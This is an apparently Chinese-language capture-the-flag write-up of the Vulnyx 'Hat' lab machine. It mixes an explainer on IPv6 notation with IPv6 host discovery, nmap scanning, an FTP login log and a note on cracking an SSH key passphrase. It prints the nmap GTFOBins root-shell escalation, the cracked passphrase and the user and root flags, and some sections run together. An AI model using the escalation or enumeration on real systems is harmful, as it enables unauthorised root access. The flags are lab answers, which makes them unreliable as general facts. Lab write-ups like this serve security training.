---
date: 2024-10-19T15:34:47+08:00
title : 'Vulnyx-Hat'
categories:
  - Target Machine
tags:
  - vulnyx
---

在 IPv6 中，以 fe80 开头的前缀代表局域网。请注意，网卡的最后三个字节与 IPv6 的最后字节相同。通过此观察，您通常可以找到网络上的特定计算机。如果没有，那么我们需要进一步分析 MAC 地址。

```text
IP V6
```

IPv6 是 "Internet Protocol Version 6" 的缩写，也被称作下一代互联网协议，它是由 IETF 小组（Internet 工程任务组Internet Engineering Task Force）设计的用来替代现行的 IPv4（现行的）协议的一种新的 IP 协议。

我们知道，Internet 的主机都有一个唯一的 IP 地址，IP 地址用一个 32 位二进制的数表示一个主机号码，但 32 位地址资源有限，已经不能满足用户的需求了，因此 Internet 研究组织发布新的主机标识方法，即 IPv6。

在 RFC1884 中（RFC 是 Request for Comments document 的缩写。RFC 实际上就是 Internet 有关服务的一些标准），规定的标准语法建议把 IPv6 地址的 128 位（16 个字节）写成 8 个 16 位的无符号整数，每个整数用 4 个十六进制位表示，这些数之间用冒号（:）分开，例如：

```text
686E：8C64：FFFF：FFFF：0：1180：96A：FFFF
```

冒号十六进制记法允许零压缩，即一串连续的0可以用一对冒号取代，例如：

FF05：0：0：0：0：0：0：B3可以定成：FF05：：B3

为了保证零压缩有一个清晰的解释，建议中规定，在任一地址中，只能使用一次零压缩。该技术对已建议的分配策略特别有用，因为会有许多地址包含连续的零串。

冒号十六进制记法结合有点十进制记法的后缀。这种结合在IPv4向IPv6换阶段特别有用。例如，下面的串是一个合法的冒号十六进制记法：

```text
0：0：0：0：0：0：128.10.1.1
```

这种记法中，虽然冒号所分隔的每一个值是一个16位的量，但每个分点十进制部分的值则指明一个字节的值。再使用零压缩即可得出：

```text
：：128.10.1.1

$ sudo arp-scan -l

$ cat vsftpd.log
[I 2021-09-28 18:43:57] >>> starting FTP server on 0.0.0.0:21, pid=475 <<<
[I 2021-09-28 18:43:57] concurrency model: async
[I 2021-09-28 18:43:57] masquerade (NAT) address: None
[I 2021-09-28 18:43:57] passive ports: None
[I 2021-09-28 18:44:02] 192.168.1.83:49268-[] FTP session opened (connect)
[I 2021-09-28 18:44:06] 192.168.1.83:49280-[] USER 'l4nr3n' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49290-[] USER 'softyhack' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49292-[] USER 'h4ckb1tu5' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49272-[] USER 'noname' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49278-[] USER 'cromiphi' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49284-[] USER 'b4el7d' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49270-[] USER 'shelldredd' failed login.
[I 2021-09-28 18:44:06] 192.168.1.83:49270-[] USER 'anonymous' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49292-[] USER 'alienum' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49280-[] USER 'k1m3r4' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49284-[] USER 'tatayoyo' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49278-[] USER 'Exploiter' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49268-[] USER 'tasiyanci' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49274-[] USER 'luken' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49270-[] USER 'ch4rm' failed login.
[I 2021-09-28 18:44:09] 192.168.1.83:49282-[] FTP session closed (disconnect).
[I 2021-09-28 18:44:09] 192.168.1.83:49280-[admin_ftp] USER 'admin_ftp' logged in.
[I 2021-09-28 18:44:09] 192.168.1.83:49280-[admin_ftp] FTP session closed (disconnect).
[I 2021-09-28 18:44:12] 192.168.1.83:49272-[] FTP session closed (disconnect).

$ ping6 -I eth0 -c 5 ff02::1
ping6: Warning: IPv6 link-local address on ICMP datagram socket may require ifname or scope-id => use: address%<ifname|scope-id>
ping6: Warning: source address might be selected on device other than: eth0
PING ff02::1 (ff02::1) from :: eth0: 56 data bytes
64 bytes from fe80::20c:29ff:fe7d:fd9c%eth0: icmp_seq=1 ttl=64 time=0.194 ms
64 bytes from fe80::20c:29ff:fee1:27df%eth0: icmp_seq=1 ttl=254 time=0.736 ms
64 bytes from fe80::707f:15ff:fe8c:568%eth0: icmp_seq=1 ttl=64 time=134 ms
64 bytes from fe80::5c57:6ff:fec0:eece%eth0: icmp_seq=1 ttl=254 time=432 ms
64 bytes from fe80::20c:29ff:fe7d:fd9c%eth0: icmp_seq=2 ttl=64 time=0.069 ms
64 bytes from fe80::20c:29ff:fee1:27df%eth0: icmp_seq=2 ttl=254 time=1.56 ms
64 bytes from fe80::707f:15ff:fe8c:568%eth0: icmp_seq=2 ttl=64 time=29.4 ms
64 bytes from fe80::5c57:6ff:fec0:eece%eth0: icmp_seq=2 ttl=254 time=355 ms
64 bytes from fe80::20c:29ff:fe7d:fd9c%eth0: icmp_seq=3 ttl=64 time=0.085 ms
64 bytes from fe80::20c:29ff:fee1:27df%eth0: icmp_seq=3 ttl=254 time=10.2 ms
64 bytes from fe80::707f:15ff:fe8c:568%eth0: icmp_seq=3 ttl=64 time=55.8 ms
64 bytes from fe80::5c57:6ff:fec0:eece%eth0: icmp_seq=3 ttl=254 time=233 ms
64 bytes from fe80::20c:29ff:fe7d:fd9c%eth0: icmp_seq=4 ttl=64 time=0.081 ms
64 bytes from fe80::20c:29ff:fee1:27df%eth0: icmp_seq=4 ttl=254 time=1.06 ms
64 bytes from fe80::707f:15ff:fe8c:568%eth0: icmp_seq=4 ttl=64 time=85.7 ms
64 bytes from fe80::5c57:6ff:fec0:eece%eth0: icmp_seq=4 ttl=254 time=282 ms
64 bytes from fe80::20c:29ff:fe7d:fd9c%eth0: icmp_seq=5 ttl=64 time=0.078 ms

--- ff02::1 ping statistics ---
5 packets transmitted, 5 received, +12 duplicates, 0% packet loss, time 4002ms
rtt min/avg/max/mdev = 0.069/95.375/431.706/137.469 ms


$ nmap -6 -iL ipv6_note.txt -p 22
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-21 02:01 EDT
Nmap scan report for fe80::20c:29ff:fee1:27df
Host is up (0.00072s latency).

PORT   STATE SERVICE
22/tcp open  ssh
MAC Address: 00:0C:29:E1:27:DF (VMware)

Nmap scan report for fe80::707f:15ff:fe8c:568
Host is up (0.028s latency).

PORT   STATE  SERVICE
22/tcp closed ssh
MAC Address: 72:7F:15:8C:05:68 (Unknown)

Nmap scan report for fe80::5c57:6ff:fec0:eece
Host is up (0.21s latency).

PORT   STATE  SERVICE
22/tcp closed ssh
MAC Address: 5E:57:06:C0:EE:CE (Unknown)

Nmap done: 3 IP addresses (3 hosts up) scanned in 0.80 seconds
```

（大体好像就是john破解个哈希然后ssh连接然后提权就行了）

```text
ilovemyself      (id_rsa)
```

GTFObins方案:

```text
TF=$(mktemp)
echo 'os.execute("/bin/sh")' > $TF
nmap --script=$TF

user.txt
d3ea66f59d9d6ea12351b415080b5457

root.txt
8b4acc39c4d068623a16a89ebecd5048
```
